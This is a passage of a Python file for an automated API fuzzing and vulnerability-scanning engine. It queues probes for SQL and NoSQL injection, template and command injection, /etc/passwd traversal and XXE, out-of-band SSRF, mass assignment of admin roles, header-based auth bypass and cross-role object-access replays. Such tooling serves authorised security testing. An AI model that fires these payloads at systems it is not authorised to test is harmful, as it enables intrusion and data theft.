#!/usr/bin/env python3
"""
api_fuzz_brain.py — Continuous Stateful API Mutation & Coverage Brain
======================================================================
Runs inside `artex-runner` via `sandbox.ActiveRunner().StartStream` (`oneshot`).
Never touches sockets or raw credentials directly: communicates exclusively via
NDJSON over stdin/stdout with Go's authoritative Control-Plane `APIFuzzManager`.

Architecture:
  - Emits `PROBES` batches for Go execution (SSRF/RoE/RPS/CookieJar/MITM safe)
  - Consumes anonymized `RESULT` summaries & `INJECT_SEED` / `STOP` messages
  - Solves 400/415/422 validation barriers dynamically (CMP-style solver)
  - Links Producer -> Consumer live IDs across multi-step CRUD flows
  - Schedules ownership-tagged BOLA, BFLA, Mass Assignment, OAST SSRF, SQLi/SSTI/RCE,
    and canonicalized AST shape coverage tracking + plateau detection
"""

import argparse
import copy
import hashlib
import json
import os
import re
import sys
import time
import urllib.parse
from collections import deque
from pathlib import Path

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
if SCRIPT_DIR not in sys.path:
    sys.path.insert(0, SCRIPT_DIR)

_COMMON_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "_common"))
if _COMMON_DIR not in sys.path:
    sys.path.insert(0, _COMMON_DIR)
from artex_guard import default_user_agent as _default_user_agent, stealth_config as _stealth_config  # noqa: E402
from api_harness_synth import parse_validation_feedback  # noqa: E402

UUID_KEY_RE = re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")
HEX_KEY_RE = re.compile(r"^[0-9a-fA-F]{16,}$")
NUM_KEY_RE = re.compile(r"^\d{3,}$")
DATE_KEY_RE = re.compile(r"^\d{4}-\d{2}-\d{2}(?:[T ]\d{2}:\d{2}.*)?$")

TYPE_CONFUSION_MUTATIONS = [
    ("type_confusion_nosql_gt", {"$gt": ""}),
    ("type_confusion_nosql_ne", {"$ne": None}),
    ("type_confusion_nosql_regex", {"$regex": ".*"}),
    ("type_confusion_array", ["artex_arr"]),
    ("type_confusion_empty_obj", {}),
    ("type_confusion_bool_true", True),
    ("type_confusion_null", None),
    ("boundary_int_max", 9223372036854775807),
    ("boundary_neg_one", -1),
    ("proto_pollution_dunder", {"__proto__": {"artex_pp": "1"}}),
    ("proto_pollution_ctor", {"constructor": {"prototype": {"artex_pp": "1"}}}),
]

STRING_MUTATIONS = [
    ("sqli_quote", "' OR '1'='1"),
    ("sqli_double_quote", "\" OR \"1\"=\"1"),
    ("sqli_sleep", "' OR SLEEP(5)-- "),
    ("sqli_pg_sleep", "'; SELECT pg_sleep(5)--"),
    ("ssti_jinja", "{{7*7}}"),
    ("ssti_mul", "{{1337*7331}}"),
    ("ssti_twig_str", "{{7*'7'}}"),
    ("ssti_el", "${7*7}"),
    ("cmdi_semi", ";id;#"),
    ("cmdi_subshell", "$(id)"),
    ("path_trav", "../../../../etc/passwd"),
    ("path_trav_double", "..%252f..%252f..%252fetc%252fpasswd"),
    ("ssrf_oast", "__OAST_URL__"),
    ("xss_canary", "\"><artex_xss_canary>"),
    ("xxe_file", "<?xml version=\"1.0\"?><!DOCTYPE a [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><a>&e;</a>"),
    ("xxe_oob", "<?xml version=\"1.0\"?><!DOCTYPE a [<!ENTITY % e SYSTEM \"__OAST_URL__\">%e;]><a/>"),
    ("crlf_hdr", "artex%0d%0aX-Artex-CRLF:1"),
    ("redirect_ext", "https://artex-redirect.invalid/p"),
    ("unicode_parser_diff", "\uff07 OR \uff11=\uff11"),
    ("nosql_str_ne", "[$ne]=1"),
]

MASS_ASSIGNMENT_FIELDS = {
    "role": "admin",
    "is_admin": True,
    "admin": True,
    "verified": True,
    "permissions": ["*"],
    "balance": 999999,
    "tier": "enterprise",
    "__proto__": {"artex_pp": True},
}

PRIV_HEADERS_BYPASS = [
    ("X-HTTP-Method-Override", "PUT"),
    ("X-Original-URL", "/admin"),
    ("X-Rewrite-URL", "/admin"),
    ("X-Forwarded-For", "127.0.0.1"),
    ("X-Real-IP", "127.0.0.1"),
    ("Origin", "https://evil.artex.test"),
]


def _normalize_map_key(k: str) -> str:
    ks = str(k)
    if UUID_KEY_RE.match(ks):
        return "<uuid>"
    if HEX_KEY_RE.match(ks):
        return "<hex>"
    if DATE_KEY_RE.match(ks):
        return "<date>"
    if NUM_KEY_RE.match(ks):
        return "<num>"
    return ks


def _scrub_text(s: str, echoed: list[str]) -> str:
    out = s
    for tok in echoed:
        if tok and len(tok) >= 3:
            out = out.replace(tok, "<MUT>")
    return out


def encode_grpc_protobuf_frame(fields: list[dict] | None = None, body: dict | None = None) -> bytes:
    """Encode a length-prefixed gRPC protobuf wire frame (1B compressed=0 + 4B BE len + protobuf payload)."""
    payload = bytearray()

    def _varint(n: int) -> bytes:
        u = int(n) & 0xFFFFFFFFFFFFFFFF
        out = bytearray()
        while u >= 0x80:
            out.append((u & 0x7F) | 0x80)
            u >>= 7
        out.append(u)
        return bytes(out)

    val_map = body if isinstance(body, dict) else {}
    field_specs = list(fields or [])
    if not field_specs and val_map:
        for idx, (k, v) in enumerate(val_map.items(), start=1):
            wt = "varint" if isinstance(v, (bool, int)) else "bytes"
            field_specs.append({"name": k, "field_num": idx, "wire_type": wt})

    for idx, fs in enumerate(field_specs, start=1):
        if not isinstance(fs, dict):
            continue
        fnum = int(fs.get("field_num") or fs.get("number") or idx)
        fname = str(fs.get("name") or "")
        wt = str(fs.get("wire_type") or "bytes").lower()
        val = val_map.get(fname)
        if wt == "varint" or isinstance(val, (bool, int)):
            iv = int(val) if isinstance(val, (bool, int)) else 1
            payload.extend(_varint((fnum << 3) | 0))
            payload.extend(_varint(iv))
        elif wt == "fixed64":
            import struct as _st
            payload.extend(_varint((fnum << 3) | 1))
            payload.extend(_st.pack("<Q", int(val) if isinstance(val, int) else 1))
        elif wt == "fixed32":
            import struct as _st
            payload.extend(_varint((fnum << 3) | 5))
            payload.extend(_st.pack("<I", int(val) if isinstance(val, int) else 1))
        else:
            raw_b = (str(val) if val is not None else "artex_grpc").encode("utf-8", errors="replace")
            payload.extend(_varint((fnum << 3) | 2))
            payload.extend(_varint(len(raw_b)))
            payload.extend(raw_b)

    import struct as _st
    return b"\x00" + _st.pack(">I", len(payload)) + bytes(payload)


def canonical_ast_shape(raw_body: str, echoed: list[str] | None = None) -> tuple[str, list[str]]:
    """
    Compute canonicalized response AST shape hash:
      - Normalizes dynamic map keys (UUID/hex/date/long ints)
      - Strips echoed mutated payload strings/canaries
      - Preserves type hierarchy & structural keys
    """
    echo_list = [str(x) for x in (echoed or []) if x is not None and str(x) != ""]
    text = _scrub_text(raw_body or "", echo_list).strip()
    if not text:
        return hashlib.sha256(b"<empty>").hexdigest()[:16], []

    leaf_keys: set[str] = set()

    def walk(node, depth: int = 0):
        if depth > 8:
            return "<max_depth>"
        if isinstance(node, dict):
            res = {}
            for k in sorted(node.keys(), key=lambda x: str(x)):
                nk = _normalize_map_key(str(k))
                leaf_keys.add(nk)
                res[nk] = walk(node[k], depth + 1)
            return res
        if isinstance(node, list):
            if not node:
                return []
            # Distinct structural shapes of first up to 3 items
            seen_items = []
            seen_s = set()
            for item in node[:5]:
                w = walk(item, depth + 1)
                sig = json.dumps(w, sort_keys=True)
                if sig not in seen_s:
                    seen_s.add(sig)
                    seen_items.append(w)
                if len(seen_items) >= 2:
                    break
            return seen_items
        if isinstance(node, bool):
            return "<bool>"
        if isinstance(node, (int, float)):
            return "<num>"
        if node is None:
            return "<null>"
        return "<str>"

    try:
        parsed = json.loads(text)
        skel = walk(parsed)
        encoded = json.dumps(skel, sort_keys=True, separators=(",", ":")).encode("utf-8")
        return hashlib.sha256(encoded).hexdigest()[:16], sorted(leaf_keys)[:32]
    except Exception:
        # Non-JSON (HTML/plain error): collapse digits/hex/UUIDs for stable bucketing
        norm = re.sub(r"[0-9a-fA-F]{8,}", "<hex>", text[:512])
        norm = re.sub(r"\d+", "<n>", norm)
        return hashlib.sha256(norm.encode("utf-8", errors="replace")).hexdigest()[:16], []


class APIFuzzBrainEngine:
    def __init__(self, harness: dict, max_requests: int = 1000, plateau_sec: int = 60, has_oast_bridge: bool = False):
        self.harness = harness
        self.targets = list(harness.get("targets") or [])
        self.sessions = harness.get("sessions") or {}
        self.primary_role = str(self.sessions.get("primary") or "default")
        self.secondary_role = str(self.sessions.get("secondary") or "")
        raw_roles = list(self.sessions.get("roles") or [])
        if not raw_roles:
            raw_roles = [r for r in (self.primary_role, self.secondary_role, "anon") if r]
        # 5-tier deduplicated principal matrix (anon, user_a/default, user_b, admin, service, ...)
        self.roles: list[str] = list(dict.fromkeys([str(r).strip() for r in raw_roles if str(r).strip()]))
        if "anon" not in self.roles:
            self.roles.append("anon")
        # 0 explicitly means unlimited requests / disabled plateau detection
        self.max_requests = max(0, int(max_requests))
        self.plateau_sec = max(0, int(plateau_sec))
        self.has_oast_bridge = bool(has_oast_bridge or harness.get("oast_bridge"))
        self.oast_url = self._resolve_oast_url()

        self.probe_seq = 0
        self.queue: deque[dict] = deque()
        self.pending: dict[str, dict] = {}
        self.seen_shapes: set[tuple[str, int, str]] = set()
        self.endpoints_covered: set[str] = set()
        self.live_vars: dict[str, list[dict]] = {}  # field -> [{val, role, producer_id, owner_fields}]
        self.dag_dispatched: set[tuple[str, str, str]] = set()
        self.auth_retried: set[tuple] = set()
        self.schema_retry_budget = max(1, int(os.environ.get("ARTEX_API_FUZZ_SCHEMA_RETRIES") or "4"))
        self.schema_retry_counts: dict[str, int] = {}
        self.solved_validations: set[str] = set()
        self.total_emitted = 0
        self.total_results = 0
        self.last_new_cov_ts = time.monotonic()
        self.stagnated = False
        self.started_ts = time.monotonic()
        self.graphql_operations: list[dict] = []
        self.escape_dispatched: set[tuple] = set()

        self._seed_initial_queue()

    def _resolve_oast_url(self) -> str:
        explicit = str(self.harness.get("oast_url") or os.environ.get("ARTEX_OAST_URL") or "").strip()
        if explicit:
            return explicit
        domain = str(self.harness.get("oast_domain") or os.environ.get("ARTEX_OAST_DOMAIN") or "").strip()
        if domain:
            return f"http://{domain}/artex-oast"
        if self.has_oast_bridge and os.environ.get("ARTEX_DISABLE_OAST_SENTINEL") != "1":
            return "__OAST_URL__"
        return ""

    def _next_probe_id(self) -> str:
        self.probe_seq += 1
        return f"p_{self.probe_seq}"

    def _render_path(self, target: dict, var_overrides: dict | None = None) -> str:
        path = str(target.get("path") or "/")
        pvars = dict(target.get("path_vars") or {})
        if var_overrides:
            pvars.update(var_overrides)
        for k, v in pvars.items():
            path = path.replace(f"{{{k}}}", str(v))
        if var_overrides:
            fallback = next((str(v) for v in var_overrides.values() if v), "")
            if fallback:
                path = re.sub(r"\{[A-Za-z0-9_.\-]*id\}", fallback, path, flags=re.I)
        # Replace any leftover template placeholders with fallback 1
        path = re.sub(r"\{[A-Za-z0-9_.\-]+\}", "1", path)
        return path

    def _make_probe(
        self,
        target: dict,
        *,
        method: str = "",
        path: str = "",
        headers: dict | None = None,
        query: dict | None = None,
        body: object = None,
        role: str = "",
        oracle_hint: str = "baseline",
        mutated_param: str = "",
        mutated_token: str = "",
        is_bola_replay: bool = False,
        created_by_role: str = "",
        owner_markers: list[str] | None = None,
        followup_get_path: str = "",
        protocol: str = "",
        raw_body_template: str = "",
        proto_fields: list | None = None,
        expected_response_keys: list[str] | None = None,
        priority: int = 1,
    ) -> dict:
        pid = self._next_probe_id()
        m = (method or target.get("method") or "GET").upper()
        p = path or self._render_path(target)
        hdrs = copy.deepcopy(target.get("headers") or {})
        if headers:
            hdrs.update(headers)
        if not any(k.lower() == "user-agent" for k in hdrs):
            hdrs["User-Agent"] = _default_user_agent()
        q = copy.deepcopy(target.get("query") or {})
        if query:
            q.update(query)
        b = copy.deepcopy(body if body is not None else target.get("body"))
        proto = str(protocol or target.get("protocol") or "").strip().lower()
        raw_tpl = str(raw_body_template if raw_body_template else (target.get("raw_body_template") or ""))
        pfields = copy.deepcopy(proto_fields if proto_fields is not None else (target.get("proto_fields") or []))
        exp_keys = list(expected_response_keys if expected_response_keys is not None else (target.get("expected_response_keys") or []))
        probe_doc = {
            "probe_id": pid,
            "endpoint_id": target.get("endpoint_id") or f"{m}:{p}",
            "method": m,
            "path": p,
            "headers": hdrs,
            "query": q,
            "body": b,
            "session_role": role or self.primary_role,
            "oracle_hint": oracle_hint,
            "priority": int(priority),
            "mutated_param": mutated_param,
            "mutated_token": mutated_token,
            "is_bola_replay": is_bola_replay,
            "created_by_role": created_by_role or self.primary_role,
            "owner_markers": owner_markers or [],
            "followup_get_path": followup_get_path,
        }
        if proto:
            probe_doc["protocol"] = proto
        if raw_tpl:
            probe_doc["raw_body_template"] = raw_tpl
        if pfields:
            probe_doc["proto_fields"] = pfields
        if exp_keys:
            probe_doc["expected_response_keys"] = exp_keys
        return probe_doc

    def _seed_initial_queue(self) -> None:
        # Phase 1: Baseline producers first (POSTs) so resource IDs flow into consumers
        producers = [t for t in self.targets if t.get("method", "").upper() == "POST"]
        others = [t for t in self.targets if t.get("method", "").upper() != "POST"]

        for t in producers + others:
            self.queue.append(self._make_probe(t, role=self.primary_role, oracle_hint="baseline"))
            if t.get("auth_required"):
                # Unauthenticated access check (BFLA/missing auth)
                self.queue.append(
                    self._make_probe(t, role="anon", oracle_hint="bfla_unauth", created_by_role="anon")
                )

        # Phase 2: Systematic parameter mutations, mass assignment & verb overrides
        for t in self.targets:
            self._enqueue_target_mutations(t)

    def _enqueue_target_mutations(self, t: dict, var_overrides: dict | None = None) -> None:
        path = self._render_path(t, var_overrides)
        method = str(t.get("method") or "GET").upper()

        # Mass assignment on state-changing endpoints
        if method in ("POST", "PUT", "PATCH") and isinstance(t.get("body"), dict):
            for mk, mv in MASS_ASSIGNMENT_FIELDS.items():
                if mk not in t["body"]:
                    mut_body = copy.deepcopy(t["body"])
                    mut_body[mk] = mv
                    self.queue.append(
                        self._make_probe(
                            t,
                            path=path,
                            body=mut_body,
                            role=self.primary_role,
                            oracle_hint="mass_assignment",
                            mutated_param=mk,
                            mutated_token=mv if isinstance(mv, str) else json.dumps(mv),
                        )
                    )

        # Verb override / BFLA / CORS probes on GET/POST endpoints
        if method in ("GET", "POST"):
            for hk, hv in PRIV_HEADERS_BYPASS:
                self.queue.append(
                    self._make_probe(
                        t,
                        path=path,
                        headers={hk: hv},
                        role="anon" if t.get("auth_required") and hk != "Origin" else self.primary_role,
                        oracle_hint="cors_probe" if hk == "Origin" else "bfla_header_bypass",
                        mutated_param=hk,
                        mutated_token=hv,
                    )
                )

        # GraphQL AST introspection, nested depth, field suggestion & alias-batching probes
        if "graphql" in path.lower() or "graphql" in str(t.get("headers", {}).get("Content-Type", "")).lower() or str(t.get("protocol", "")).lower() == "graphql":
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body={"query": "{__schema{queryType{name}mutationType{name}types{name fields{name args{name type{name kind}}}}}}"},
                    role="anon",
                    oracle_hint="graphql_introspection",
                    mutated_param="query",
                    mutated_token="__schema",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body={"query": "{artexNonExistentFieldProbe991}"},
                    role=self.primary_role,
                    oracle_hint="graphql_field_suggestion",
                    mutated_param="query",
                    mutated_token="artexNonExistentFieldProbe991",
                )
            )
            aliases = " ".join(f"a{i}:__typename" for i in range(12))
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body={"query": f"query{{{aliases}}}"},
                    role=self.primary_role,
                    oracle_hint="graphql_alias_batch",
                    mutated_param="alias_batch",
                    mutated_token="12x",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body=[{"query": "{__typename}"}, {"query": "{__typename}"}, {"query": "{__typename}"}],
                    role=self.primary_role,
                    oracle_hint="graphql_batch",
                    mutated_param="batch",
                    mutated_token="array_3x",
                )
            )
            # Mutation & variable injection AST probe on GraphQL endpoints
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body={"query": "query($id:ID){node(id:$id){__typename}}", "variables": {"id": "' OR '1'='1"}},
                    role=self.primary_role,
                    oracle_hint="graphql_sqli_var",
                    mutated_param="variables.id",
                    mutated_token="' OR '1'='1",
                )
            )
            # Unauthenticated GraphQL batch, alias & mutation auth-bypass probes
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body=[
                        {"query": "{__typename}"},
                        {"query": "{__schema{queryType{name}mutationType{name}}}"},
                    ],
                    role="anon",
                    oracle_hint="graphql_batch_auth",
                    mutated_param="batch_auth",
                    mutated_token="anon_array_2x",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    body={"query": f"query{{{aliases}}}"},
                    role="anon",
                    oracle_hint="graphql_alias_auth",
                    mutated_param="alias_auth",
                    mutated_token="anon_12x",
                )
            )
            if isinstance(t.get("body"), dict) and "mutation" in str(t["body"].get("query") or "").lower():
                self.queue.append(
                    self._make_probe(
                        t,
                        method="POST",
                        path=path,
                        body=copy.deepcopy(t["body"]),
                        role="anon",
                        oracle_hint="graphql_mutation_auth",
                        mutated_param="mutation_auth",
                        mutated_token="anon_mutation",
                    )
                )

        # gRPC Reflection, length-prefixed protobuf wire framing, transcoded JSON & gRPC-Web probes
        proto_low = str(t.get("protocol", "")).lower()
        ct_low = str((t.get("headers") or {}).get("Content-Type", "")).lower()
        if proto_low == "grpc" or "grpc" in ct_low or re.search(r"/[A-Za-z0-9_.]+\.[A-Za-z0-9_]+/[A-Za-z0-9_]+$", path):
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path="/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo",
                    headers={"Content-Type": "application/grpc-web+proto", "X-Grpc-Web": "1"},
                    body={"list_services": "*"},
                    proto_fields=[{"name": "list_services", "field_num": 7, "wire_type": "string"}],
                    role="anon",
                    oracle_hint="grpc_reflection",
                    mutated_param="list_services",
                    mutated_token="ServerReflection",
                )
            )
            pfields = list(t.get("proto_fields") or [])
            grpc_body = copy.deepcopy(t.get("body") if isinstance(t.get("body"), dict) else {})
            for pf in pfields:
                if isinstance(pf, dict) and pf.get("name") and pf["name"] not in grpc_body:
                    wt = str(pf.get("wire_type") or "bytes").lower()
                    grpc_body[pf["name"]] = 1 if wt in ("varint", "fixed32", "fixed64") else "artex_grpc"
            import base64 as _b64
            framed_b64 = _b64.b64encode(encode_grpc_protobuf_frame(pfields, grpc_body)).decode("ascii")
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    protocol="grpc",
                    headers={"Content-Type": "application/grpc+proto", "TE": "trailers"},
                    body=grpc_body or {"id": 1, "role": "admin"},
                    proto_fields=pfields or [{"name": "id", "field_num": 1, "wire_type": "varint"}, {"name": "role", "field_num": 2, "wire_type": "bytes"}],
                    raw_body_template=framed_b64,
                    role="anon",
                    oracle_hint="grpc_protobuf_length_prefixed",
                    mutated_param="grpc_wire",
                    mutated_token="length_prefixed_anon",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="POST",
                    path=path,
                    protocol="grpc",
                    headers={"Content-Type": "application/grpc-web-text"},
                    body={"id": {"$ne": None}, "admin": True},
                    role=self.primary_role,
                    oracle_hint="grpc_transcode_confusion",
                    mutated_param="grpc_body",
                    mutated_token="grpc_web",
                )
            )

        # WebSocket handshake CSWSH & binary/ping/json frame sequence probes
        ws_url = str(t.get("url") or path).lower()
        if proto_low in ("ws", "wss") or ws_url.startswith(("ws://", "wss://")) or "/ws" in path.lower() or "websocket" in path.lower():
            self.queue.append(
                self._make_probe(
                    t,
                    method="GET",
                    path=path,
                    headers={"Origin": "https://evil.artex.invalid"},
                    role=self.primary_role,
                    oracle_hint="ws_cswsh_handshake",
                    mutated_param="Origin",
                    mutated_token="https://evil.artex.invalid",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="GET",
                    path=path,
                    body={"action": "admin", "role": "admin", "ping": "artex_ws"},
                    role=self.primary_role,
                    oracle_hint="ws_binary_frame",
                    mutated_param="action",
                    mutated_token="admin",
                )
            )
            self.queue.append(
                self._make_probe(
                    t,
                    method="GET",
                    path=path,
                    body="artex_ping",
                    role=self.primary_role,
                    oracle_hint="ws_ping_frame",
                    mutated_param="ping",
                    mutated_token="artex_ping",
                )
            )

        # State-changing race/idempotency check probe
        if method in ("POST", "PUT", "PATCH") and not re.search(r"login|logout|auth", path, re.I):
            self.queue.append(
                self._make_probe(t, path=path, role=self.primary_role, oracle_hint="race_idempotency")
            )

        # Per-parameter injection + type-confusion mutations
        for p in t.get("parameters") or []:
            pname = str(p.get("name") or "")
            pin = str(p.get("in") or "query").lower()
            if not pname:
                continue
            risks = set(p.get("risks") or [])
            for tag, val in STRING_MUTATIONS:
                if "__OAST_URL__" in str(val):
                    if not self.oast_url:
                        continue
                    val = str(val).replace("__OAST_URL__", self.oast_url)
                if tag == "ssrf_oast" and risks and "ssrf" not in risks and "url" not in pname.lower():
                    continue
                self._enqueue_param_probe(t, path, pname, pin, f"{tag}", val)
            if pin == "json":
                for tag, val in TYPE_CONFUSION_MUTATIONS:
                    self._enqueue_param_probe(t, path, pname, pin, tag, val)

    def _enqueue_param_probe(self, t: dict, path: str, pname: str, pin: str, tag: str, val: object) -> None:
        if pin == "query":
            self.queue.append(
                self._make_probe(
                    t,
                    path=path,
                    query={pname: val},
                    oracle_hint=tag,
                    mutated_param=pname,
                    mutated_token=str(val),
                )
            )
        elif pin == "path":
            # Replace {pname} with encoded mutation
            raw_path = str(t.get("path") or "/")
            mpath = raw_path.replace(f"{{{pname}}}", str(val))
            mpath = re.sub(r"\{[A-Za-z0-9_.\-]+\}", "1", mpath)
            self.queue.append(
                self._make_probe(
                    t,
                    path=mpath,
                    oracle_hint=tag,
                    mutated_param=pname,
                    mutated_token=str(val),
                )
            )
        elif pin == "header":
            self.queue.append(
                self._make_probe(
                    t,
                    path=path,
                    headers={pname: str(val)},
                    oracle_hint=tag,
                    mutated_param=pname,
                    mutated_token=str(val),
                )
            )
        else:
            # json or form body (supports dotted nested paths)
            body = copy.deepcopy(t.get("body") if isinstance(t.get("body"), dict) else {})
            parts = pname.split(".")
            cur = body
            for part in parts[:-1]:
                if not isinstance(cur.get(part), dict):
                    cur[part] = {}
                cur = cur[part]
            cur[parts[-1]] = val
            self.queue.append(
                self._make_probe(
                    t,
                    path=path,
                    body=body,
                    oracle_hint=tag,
                    mutated_param=pname,
                    mutated_token=json.dumps(val) if isinstance(val, (dict, list)) else str(val),
                )
            )

    def next_batch(self, batch_size: int = 8) -> list[dict]:
        st_cfg = _stealth_config()
        eff_batch = batch_size
        if st_cfg.get("max_concurrent", 0) > 0:
            eff_batch = min(eff_batch, max(1, int(st_cfg["max_concurrent"])))
        suppress_brute = os.environ.get("ARTEX_STEALTH_SUPPRESS_BRUTE") == "1"
        # Sort stable FIFO per priority tier descending so priority>=2 probes dispatch ahead of baseline noise
        if any(int(p.get("priority", 1)) >= 2 for p in self.queue):
            ordered = sorted(self.queue, key=lambda pr: -int(pr.get("priority", 1)))
            self.queue = deque(ordered)
        out: list[dict] = []
        while self.queue and len(out) < eff_batch and (self.max_requests <= 0 or self.total_emitted < self.max_requests):
            probe = self.queue.popleft()
            if suppress_brute and probe.get("oracle_hint") in ("sqli_sleep", "sqli_pg_sleep", "xss_canary", "xxe_oob"):
                continue
            self.pending[probe["probe_id"]] = probe
            self.total_emitted += 1
            out.append(probe)
        return out

    def handle_inject_seed(self, seed: dict) -> None:
        method = str(seed.get("method") or "GET").upper()
        raw_path = str(seed.get("path") or "").strip()
        if not raw_path and seed.get("url"):
            u = urllib.parse.urlparse(str(seed.get("url")))
            raw_path = u.path or "/"
            if u.query:
                raw_path = f"{raw_path}?{u.query}"
        path = raw_path or "/"
        params_list = seed.get("parameters") if seed.get("parameters") is not None else seed.get("params")
        hdrs = dict(seed.get("headers") or {})
        ct = str(seed.get("content_type") or "").strip()
        if ct and not any(str(k).lower() == "content-type" for k in hdrs):
            hdrs["Content-Type"] = ct
        raw_body = seed.get("body")
        if isinstance(raw_body, str) and raw_body.strip().startswith(("{", "[")):
            try:
                raw_body = json.loads(raw_body)
            except Exception:
                pass
        query_obj = seed.get("query") if isinstance(seed.get("query"), dict) else {}
        body_keys = list(raw_body.keys()) if isinstance(raw_body, dict) else []
        query_keys = list(query_obj.keys())
        inferred_params = [
            {"name": k, "in": "json", "risks": []} for k in body_keys
        ] + [
            {"name": k, "in": "query", "risks": []} for k in query_keys
        ]
        target = {
            "endpoint_id": seed.get("endpoint_id") or f"{method}:{path}",
            "method": method,
            "path": path,
            "protocol": str(seed.get("protocol") or "").strip().lower(),
            "auth_required": bool(seed.get("auth_required", True)),
            "headers": hdrs,
            "query": query_obj,
            "body": raw_body if raw_body is not None else {},
            "raw_body_template": str(seed.get("raw_body_template") or ""),
            "proto_fields": list(seed.get("proto_fields") or []),
            "expected_response_keys": list(seed.get("expected_response_keys") or []),
            "parameters": params_list if params_list is not None else inferred_params,
        }
        if isinstance(target["body"], list) and not params_list:
            target["parameters"] = [
                {"name": k, "in": "query", "risks": []} for k in (seed.get("query") or {}).keys()
            ]
        self.queue.appendleft(self._make_probe(target, role=self.primary_role, oracle_hint="injected_seed", priority=3))
        if not any(x.get("endpoint_id") == target["endpoint_id"] for x in self.targets):
            self.targets.append(target)
        self.stagnated = False
        self.last_new_cov_ts = time.monotonic()
        self._enqueue_target_mutations(target)

    def handle_result(self, res: dict) -> dict | None:
        pid = str(res.get("probe_id") or "")
        probe = self.pending.pop(pid, {})
        self.total_results += 1

        eid = str(res.get("endpoint_id") or probe.get("endpoint_id") or "")
        status = int(res.get("status") or 0)
        body_excerpt = str(res.get("body_excerpt") or "")
        echoed = [probe.get("mutated_token", ""), str(res.get("oast_token") or "")]
        shape_hash, leaf_keys = canonical_ast_shape(body_excerpt, echoed=echoed)

        cov_key = (eid, status, shape_hash)
        new_cov = False
        if status > 0 and cov_key not in self.seen_shapes:
            self.seen_shapes.add(cov_key)
            self.last_new_cov_ts = time.monotonic()
            self.stagnated = False
            new_cov = True
        if eid and status > 0:
            self.endpoints_covered.add(eid)

        # 0. Capture GraphQL introspection schema fields/mutations when returned
        if 200 <= status < 300 and "__schema" in body_excerpt:
            self._ingest_graphql_introspection(body_excerpt)

        # 1. Consolidated closed-loop 400/415/422 validation & Content-Type schema repair
        if status in (400, 415, 422) and eid:
            self._handle_4xx_validation_repair(eid, status, res, probe, body_excerpt, shape_hash)

        # 2. Multi-hop Producer -> Consumer dependency binding across path/query/json/form/header & 5-tier BOLA/BFLA matrix
        extracted = res.get("extracted_vars") or {}
        if isinstance(extracted, dict) and extracted and 200 <= status < 300:
            owner_markers = [str(v) for v in (res.get("owner_markers") or []) if v]
            probe_role = str(probe.get("session_role") or self.primary_role)
            for ek, ev in extracted.items():
                if not ev:
                    continue
                self.live_vars.setdefault(str(ek), []).append({
                    "val": str(ev),
                    "role": probe_role,
                    "producer_id": eid,
                    "owner_fields": owner_markers,
                })
                for target in self.targets:
                    tid = str(target.get("endpoint_id") or "")
                    if tid == eid:
                        continue
                    deps = [d for d in (target.get("setup_dependencies") or []) if d.get("producer_id") == eid]
                    matched_locs: list[tuple[str, str]] = []
                    for d in deps:
                        if str(d.get("extract_field") or ek).lower() == str(ek).lower() or d.get("producer_id") == eid:
                            iv = str(d.get("inject_var") or ek)
                            ii = str(d.get("inject_in") or "path").lower()
                            matched_locs.append((ii, iv))
                    for p in (target.get("parameters") or []):
                        pn = str(p.get("name") or "")
                        pi = str(p.get("in") or "query").lower()
                        if pn.lower() == str(ek).lower():
                            matched_locs.append((pi, pn))
                    if f"{{{ek}}}" in str(target.get("path") or ""):
                        matched_locs.append(("path", str(ek)))
                    if not matched_locs:
                        continue
                    # Dedup same (target, field, value) injection so multi-hop DAG converges cleanly
                    dedup_key = (tid, str(ek), str(ev))
                    if dedup_key in self.dag_dispatched:
                        continue
                    self.dag_dispatched.add(dedup_key)

                    cpath = self._render_path(target, {ek: str(ev)})
                    cquery = dict(target.get("query") or {})
                    chdrs = dict(target.get("headers") or {})
                    cbody = copy.deepcopy(target.get("body") if isinstance(target.get("body"), dict) else {})
                    for loc_in, var_name in matched_locs:
                        if loc_in == "path":
                            cpath = self._render_path(target, {var_name: str(ev), ek: str(ev)})
                        elif loc_in == "query":
                            cquery[var_name] = str(ev)
                        elif loc_in == "header":
                            if var_name.lower() == "authorization" and not str(ev).lower().startswith("bearer "):
                                chdrs[var_name] = f"Bearer {ev}"
                            else:
                                chdrs[var_name] = str(ev)
                        elif loc_in in ("json", "form"):
                            cbody[var_name] = ev

                    self.queue.appendleft(
                        self._make_probe(
                            target,
                            path=cpath,
                            query=cquery,
                            headers=chdrs,
                            body=cbody if cbody else None,
                            role=self.primary_role,
                            oracle_hint="dag_consumer",
                        )
                    )
                    # Schedule differential cross-tenant / vertical privilege matrix across all 5 tiers
                    for alt_role in self.roles:
                        if alt_role == self.primary_role:
                            continue
                        hint = "bola_anon_replay" if alt_role == "anon" else "bola_idor_replay"
                        self.queue.appendleft(
                            self._make_probe(
                                target,
                                path=cpath,
                                query=cquery,
                                headers=chdrs,
                                body=cbody if cbody else None,
                                role=alt_role,
                                oracle_hint=hint,
                                is_bola_replay=True,
                                created_by_role=probe_role,
                                owner_markers=[str(ev)] + owner_markers,
                            )
                        )

        # 3. Dynamic 401/403/415/422 fallback across unexercised roles, Content-Types & schema repair
        if status in (401, 403) and eid and not probe.get("is_bola_replay"):
            probe_role = str(probe.get("session_role") or self.primary_role)
            rkey = (eid, probe_role)
            if rkey not in self.auth_retried:
                self.auth_retried.add(rkey)
